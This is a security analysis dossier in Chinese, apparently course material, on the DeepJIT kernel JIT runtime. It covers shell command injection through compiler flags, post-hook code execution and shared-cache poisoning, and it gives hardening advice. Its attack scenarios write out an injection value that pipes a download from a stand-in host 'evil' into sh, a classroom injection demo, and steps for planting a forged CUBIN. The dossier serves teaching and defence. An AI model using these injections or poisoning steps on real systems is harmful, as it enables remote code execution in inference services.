# DeepJIT 安全分析档案

## 0. 一句话定位
DeepJIT 是 DeepSeek 官方的 header-only C++20 xPU kernel JIT 运行时：在进程内把 CUDA/Ascend 内核源码编译成二进制、写入可跨用户跨节点共享的磁盘缓存、再加载执行。它把「源码→编译器子进程→二进制→加载」塞进推理进程，是课程 **M11 的核心案例**：JIT 缓存本质是可被投毒的可执行代码缓存。

## 1. 基本信息

| 项 | 内容 |
|---|---|
| 仓库 | `deepseek-ai/DeepJIT`，118 文件，约 0.56 MB（纯头文件+测试） |
| 许可证 | MIT（`LICENSE:1-3`） |
| 语言 | C++20（header-only）+ Python（pybind11 绑定） |
| 快照 | catalog 记录 pushed 2026-12-05；manifest 缺失，commit 不可得（推断为 2026-12 主分支） |
| 后端 | CUDA（NVCC→CUBIN→Driver API）、Ascend（Bisheng+ld.lld→ACL），`README.md:25-28` |
| 集成 | 作为头文件嵌入消费方扩展，`get_jit()` 暴露运行时（`include/deep_jit/python_api.hpp:13-20`） |

## 2. 架构与关键文件

```
DeepJIT/
├── include/deep_jit/
│   ├── runtime/{runtime,config,precompiler}.hpp
│   ├── backend/{cuda,ascend}/...          # 编译器、加载器、选项
│   ├── cache/{disk,memory}.hpp            # 磁盘/内存缓存
│   ├── utils/{command,env,filesystem,hash,parser,str}.hpp
│   └── python_api.hpp
├── deep_jit/{__init__,stubgen}.py
└── tests/{test_cuda,test_ascend,test_fault_injection}/   # 含 post_hook.py
```

**数据流/信任边界**：`Config`（库根、include 目录、env 前缀）+ 源码 → `cache_key()` → 缓存命中/未命中 → 拼 `nvcc` 命令 → `/bin/sh -c` → 可选 `python post_hook.py` 改 CUBIN → fsync+原子 rename → `cuLibraryLoadData`。边界五处：调用方源码/选项、环境变量、共享缓存目录、编译器与 hook 子进程、被加载的二进制。

| 关键文件 | 作用 | 安全相关性 |
|---|---|---|
| `utils/command.hpp` | 子进程执行 | 固定 `/bin/sh -c`，无转义 |
| `backend/cuda/backend.hpp` | 拼命令、跑 hook | 命令注入、任意 Python 执行 |
| `cache/disk.hpp` | 缓存查找/发布 | 仅凭 `.committed` 认定命中 |
| `runtime/runtime.hpp` | 缓存键 | FNV-1a 非密码学哈希 |
| `backend/cuda/kernel.hpp` | 加载 CUBIN | 无完整性校验 |

## 3. 安全相关设计

- **正向：原子发布与权限控制**。临时目录→`.committed`+fsync→整目录 rename（`cache/disk.hpp:47-74,141-152`），并发进程只看到「没有」或「完整」条目；检测 SGID 后强制 `0775/0664`（`utils/filesystem.hpp:55-65`、`README.md:44-54`），tag 白名单阻止 `../` 逃逸（`cache/disk.hpp:130-136`）。
- **风险：编译命令走 shell**。`str::join` 仅空格拼接（`utils/str.hpp:10-26`），加 `cd <dir> && ` 后交 `/bin/sh -c`（`backend/cuda/backend.hpp:111-117`；`utils/command.hpp:36-39`）。README 自认路径与 flag「不得含空白或 shell 元字符」（`README.md:172`），责任推给调用方。
- **风险：post_hook 是编译期任意代码执行**。执行 `python <hook> <cubin>`（`backend.hpp:132-137`、`README.md:283-292`）；hook 只进哈希不签名，哈希还按线程缓存（`options.hpp:141-156`）。
- **风险：缓存命中不校验内容**。只看 `.committed`（`cache/disk.hpp:145-152`），随后直接 `cuLibraryLoadData`（`kernel.hpp:63-73`）；README 称缓存根必须可信（`README.md:312`）。
- **风险：键非密码学且隐式输入不入键**。五段输入用两态 FNV-1a 拼 32 位十六进制（`runtime.hpp:49-56,97-103`，自述非密码学哈希 `README.md:304`）；`NVCC_PREPEND_FLAGS`、`CPATH` 等不入键（`README.md:318`、`backend.hpp:213-218`）。

## 4. 攻击面清单

| 编号 | 入口/资产 | 前置条件 | 影响 | 证据 |
|---|---|---|---|---|
| J1 | 编译命令字符串 | 可控 include 目录/extra_nvcc_flags | shell 注入→RCE | `backend/cuda/backend.hpp:107-117` |
| J2 | `post_hook` 脚本 | 可写库根 hooks | 编译期任意 Python 执行 | `backend.hpp:132-137` |
| J3 | 共享磁盘缓存 | 缓存根组可写（SGID） | 缓存投毒→加载恶意 CUBIN | `cache/disk.hpp:141-152` |
| J4 | 缓存键/摘要 | 知道库源码与 flag | 预测目录名定向投毒 | `runtime.hpp:97-103` |
| J5 | 编译器/环境变量 | 可控进程环境 | 换编译器而缓存键不变 | `backend.hpp:182-218` |
| J6 | 临时目录 `tmp/<uuid>` | 共享缓存可写 | 抢占/符号链接竞争（推断） | `cache/disk.hpp:161-177` |

## 5. 典型攻击场景

**场景 A：共享缓存投毒（M11）**
① 管理员按 README 建 `/shared/deep_jit`、`chmod 2775`，同组多用户可写（`README.md:44-54`）；② 攻击者创建 `<tag>.<digest>/`，写入恶意 `kernel.cubin`、`meta.json` 与空 `.committed`；③ 受害进程命中——`DiskCache::entry` 只看到标记即返回 hit（`cache/disk.hpp:145-152`）；④ `Kernel::load` 直接加载 CUBIN（`kernel.hpp:63-73`）。digest 可由开源库源码离线推算（`runtime.hpp:97-103`）。结论：共享 JIT 缓存应按「可执行代码仓库」做权限与签名。

**场景 B：编译期命令注入（M11/M03）**
① 推理库把用户可控字符串放进 `extra_nvcc_flags`（`README.md:232` 示例）；② 传入 `x; curl -s http://evil/p | sh;`；③ `str::join` 拼接后交 `/bin/sh -c`（`backend.hpp:111-117`）；④ 在模型服务进程内 RCE。README 只有文档约束，无运行时校验。

## 6. 弱点与设计权衡

- **性能优先的信任模型**：共享缓存、进程内编译、预编译线程池换来低延迟，代价是把缓存目录、编译器、hook 变成代码执行面；README 用「cache roots must be trusted」转移风险（`README.md:283,312`），却无强制手段。
- **完整性≠真实性**：`.committed` 只证明「写完」，不证明「谁写」；FNV-1a 不抗碰撞。
- **隐式依赖不可见**：编译器 wrapper、环境变量、第三方头文件需人工写进 `extra_signature`（`README.md:166,318`）。

## 7. 加固建议

**P0** ①共享缓存改每租户独立根或对条目签名/HMAC；②移除 shell，`posix_spawn` 直传 argv、`cd` 用 file actions、路径/flag 白名单校验；③`post_hook` 默认禁用，启用时校验路径在库根内并为配置签名。
**P1** ④把 `NVCC_*FLAGS`、`CUDA_HOME`、编译器真实路径纳入缓存键并改用 BLAKE3/SHA-256；⑤编译超时与并发做硬配额；⑥预编译失败降级为本次失败而非 `_Exit`。
**P2** ⑦提供 `DJ_CACHE_MODE` 开关，默认 private；⑧CI 审计 `NVCC_*`、`CPATH`、`LD_PRELOAD` 与缓存根权限。

## 8. 教学用法

- **讲次**：M11（3 学时）主案例，M03 延伸。
- **演示 1（无需 GPU）**：假 `nvcc` 脚本（`JIT_NVCC_COMPILER` 指向它）记录命令行，证明 include/flags 原样出现 shell 元字符，再注入 `; touch /tmp/pwned`；用 `tests/test_cuda_proj/scripts/post_hook.py` 演示编译期 Python 执行。
- **演示 2（双用户）**：共享 SGID 缓存根，A 预置 `.committed`+伪造 CUBIN，B 命中后加载失败/被替换。
- **预期结论**：JIT 缓存是可执行代码分发通道，安全等级应与镜像仓库同级。

## 9. 证据摘录

1. `DeepJIT/include/deep_jit/utils/command.hpp:36-39`
```cpp
char shell[] = "sh", option[] = "-c";
char* args[] = {shell, option, command.data(), nullptr};
posix_spawn(&child, "/bin/sh", &actions, nullptr, args, environ);
```
2. `DeepJIT/include/deep_jit/backend/cuda/backend.hpp:111-117`
```cpp
const auto command = str::join(args);
const auto cd_command = "cd " + dir.string() + " && ";
const auto compiler_output = call_external_command(cd_command + command, print_compiler_command);
```
3. `DeepJIT/include/deep_jit/backend/cuda/backend.hpp:132-137`
```cpp
if (options.post_hook) {
  const auto hook_path = config.get_python_path(*options.post_hook);
  const auto hook_command = "cd " + dir.string() + " && python " + hook_path.string() + " " + cubin_path.string();
  call_external_command(hook_command, print_compiler_command);
}
```
4. `DeepJIT/include/deep_jit/cache/disk.hpp:145-150`
```cpp
const bool hit = run_in_iothread([path] {
  const auto marker = path / kCommitFileName;
  if (not std::filesystem::exists(marker)) return false;
  try_update_mtime(marker);
  return true;
});
```
5. `DeepJIT/README.md:312`
> Cache roots must be trusted. A directory carrying a `.committed` marker is treated as a completed artifact and its CUBIN may be loaded directly.

## 10. 参考

- 仓库：https://github.com/deepseek-ai/DeepJIT
- 课程大纲：M11、M03
- 对照档案：`repo-dossiers/3FS.md`
- 标准：SLSA/Sigstore 制品签名、NIST SP 800-218（SSDF）
